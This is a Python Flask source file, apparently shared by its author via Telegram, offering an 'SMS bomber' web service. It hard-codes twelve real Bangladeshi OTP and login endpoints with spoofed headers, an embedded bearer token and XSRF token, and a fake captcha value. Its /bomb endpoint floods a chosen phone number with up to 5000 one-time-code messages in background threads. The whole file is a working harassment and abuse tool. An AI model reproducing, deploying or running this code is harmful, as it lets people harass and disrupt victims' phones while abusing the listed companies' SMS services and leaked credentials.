# 12 API SMS BOMBER API
# CREDIT @EXUCODER
# Telegram: https://t.me/EXUCODEX

from flask import Flask, request, jsonify
import threading
import requests
import time
import os
from concurrent.futures import ThreadPoolExecutor

app = Flask(__name__)

# API endpoints configuration
APIS = [
    {
        "name": "PBS OTP",
        "url": "https://apialpha.pbs.com.bd/api/OTP/generateOTP",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Origin": "http://pbs.com.bd",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{"userPhone":"{msisdn}","otp":""}'
    },
    {
        "name": "BD Tickets",
        "url": "https://api.bdtickets.com:20100/v1/auth",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://bdtickets.com",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"createUserCheck":true,"phoneNumber":"+88{msisdn}","applicationChannel":"WEB_APP"}}'
    },
    {
        "name": "Shikho",
        "url": "https://api.shikho.com/auth/v2/send/sms",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://shikho.com",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"phone":"88{msisdn}","type":"student","auth_type":"signup","vendor":"shikho"}}'
    },
    {
        "name": "DeepToPlay",
        "url": "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        "data_template": '{{"number":"+88{msisdn}"}}'
    },
    {
        "name": "eCourier",
        "url": "https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile={msisdn}",
        "method": "GET",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Accept": "*/*",
            "Origin": "https://ecourier.com.bd",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": None
    },
    {
        "name": "Sundarban Courier",
        "url": "https://api-gateway.sundarbancourierltd.com/graphql",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Origin": "https://customer.sundarbancourierltd.com",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"operationName":"CreateAccessToken","variables":{{"accessTokenFilter":{{"userName":"{msisdn}"}}}},"query":"mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) {{\\n  createAccessToken(accessTokenFilter: $accessTokenFilter) {{\\n    message\\n    statusCode\\n    result {{\\n      phone\\n      otpCounter\\n      __typename\\n    }}\\n    __typename\\n  }}\\n}}"}}'
    },
    {
        "name": "Shomvob",
        "url": "https://backend-api.shomvob.co/api/v2/otp/phone",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY1OTg5NTcwOH0.IOdKen62ye0N9WljM_cj3Xffmjs3dXUqoJRZ_1ezd4Q",
            "Origin": "https://app.shomvob.co",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"phone":"88{msisdn}","is_retry":0}}'
    },
    {
        "name": "Bioscope",
        "url": "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        "data_template": '{{"number":"+88{msisdn}"}}'
    },
    {
        "name": "Grameenphone",
        "url": "https://weblogin.grameenphone.com/backend/api/v1/otp",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://weblogin.grameenphone.com",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"msisdn":"{msisdn}"}}'
    },
    {
        "name": "Kirei BD",
        "url": "https://frontendapi.kireibd.com/api/v2/send-login-otp",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "X-Requested-With": "XMLHttpRequest",
            "Origin": "https://kireibd.com",
            "X-XSRF-TOKEN": "eyJpdiI6IkdMYnZsckkwTjVtMUZEMUxOWWhFOGc9PSIsInZhbHVlIjoiNTd6akQzSWNqeEZlOUVaaXVSRFFpQVV0WitRbmxuN1VFRlZUNk9GMTZXR1dIS2loNXdGSU1WWVp1MGVLdHhDRXZCZjlkZXZRNHJjM2p0L2VvWHdnamJScEZ4Tis1dXM0QUFxZ09ZM3dWTWN6UlF4Zm4rWmFhZTZHWlBpaDY3UTciLCJtYWMiOiIzN2JhZmFhZDVkODI3NzE4ZmY2ODlmMGE5ZDhjNTgwMTM2OGJiMjQyYjFkMjc1OGNiZTBmMmM2NmI4YTY4ZTYxIiwidGFnIjoiIn0="
        },
        "data_template": '{{"email":"{msisdn}"}}'
    },
    {
        "name": "GariBook",
        "url": "https://api.garibookadmin.com/api/v4/user/login",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Origin": "https://garibook.com",
            "X-Requested-With": "mark.via.gp"
        },
        "data_template": '{{"mobile":"+88{msisdn}","recaptcha_token":"garibookcaptcha","channel":"web"}}'
    },
    {
        "name": "Chorki",
        "url": "https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en",
        "method": "POST",
        "headers": {
            "User-Agent": "Mozilla/5.0 (Linux; Android 11; Redmi Note 8 Pro Build/RP1A.200720.011) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        "data_template": '{{"number":"+88{msisdn}"}}'
    }
]


def send_request(api_config, msisdn, attempt):
    """Send request to a single API endpoint"""
    try:
        url = api_config["url"].format(msisdn=msisdn)
        headers = api_config["headers"]

        if api_config["method"] == "POST":
            if api_config["data_template"]:
                data = api_config["data_template"].format(msisdn=msisdn)
                response = requests.post(
                    url,
                    headers=headers,
                    data=data,
                    timeout=10
                )
            else:
                response = requests.post(
                    url,
                    headers=headers,
                    timeout=10
                )
        else:  # GET
            response = requests.get(
                url,
                headers=headers,
                timeout=10
            )

        return {
            "api": api_config["name"],
            "attempt": attempt,
            "status_code": response.status_code,
            "success": response.status_code in [200, 201, 202],
            "response_time": response.elapsed.total_seconds()
        }
    except Exception as e:
        return {
            "api": api_config["name"],
            "attempt": attempt,
            "status_code": 0,
            "success": False,
            "error": str(e)
        }


def bomb_sms(msisdn, amount=36):
    """Main function to send SMS bombing requests with configurable amount"""
    results = []

    with ThreadPoolExecutor(max_workers=30) as executor:
        futures = []
        api_count = len(APIS)

        for i in range(amount):
            api = APIS[i % api_count]
            attempt = (i // api_count) + 1
            futures.append(
                executor.submit(send_request, api, msisdn, attempt)
            )
            time.sleep(0.05)

        for future in futures:
            results.append(future.result())

    return {
        "total_apis": api_count,
        "total_requests": amount,
        "results": results
    }


@app.route('/')
def home():
    """Root endpoint"""
    return jsonify({
        "service": "SMS Bomber API",
        "version": "1.0",
        "status": "active",
        "developer": "EXUCODER",
        "telegram": "https://t.me/EXUCODEX",
        "endpoints": {
            "/bomb": "GET - Start SMS bombing (params: num, amount)",
            "/bomb/status": "GET - Service status"
        }
    })


@app.route('/bomb', methods=['GET'])
def sms_bomb():
    """Main API endpoint for SMS bombing
    Usage: /bomb?num=017********&amount=500
    """
    msisdn = request.args.get('num')
    amount = request.args.get('amount', default=36, type=int)

    if not msisdn:
        return jsonify({
            "success": False,
            "message": "num parameter is required",
            "example": "/bomb?num=017********&amount=500"
        }), 400

    # Validate phone number format (Bangladeshi)
    if not msisdn.isdigit() or len(msisdn) != 11:
        return jsonify({
            "success": False,
            "message": "Invalid num format. Must be 11 digits (e.g., 017********)"
        }), 400

    # Validate amount
    if amount < 1 or amount > 5000:
        return jsonify({
            "success": False,
            "message": "amount must be between 1 and 5000"
        }), 400

    # Start bombing in background thread
    threading.Thread(
        target=bomb_sms,
        args=(msisdn, amount),
        daemon=True
    ).start()

    return jsonify({
        "success": True,
        "total_apis": len(APIS),
        "message": "SMS bombing started successfully",
        "target": msisdn,
        "amount": amount,
        "Api Owner": "https://t.me/EXUCODEX",
        "status": "running_in_background",
        "expected_requests": amount
    })


@app.route('/bomb/status', methods=['GET'])
def get_status():
    """Get status of the bombing service"""
    return jsonify({
        "service": "SMS Bombing API",
        "version": "1.0",
        "status": "active",
        "total_apis_configured": len(APIS),
        "developer": "EXUCODER",
        "telegram": "https://t.me/EXUCODEX"
    })


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
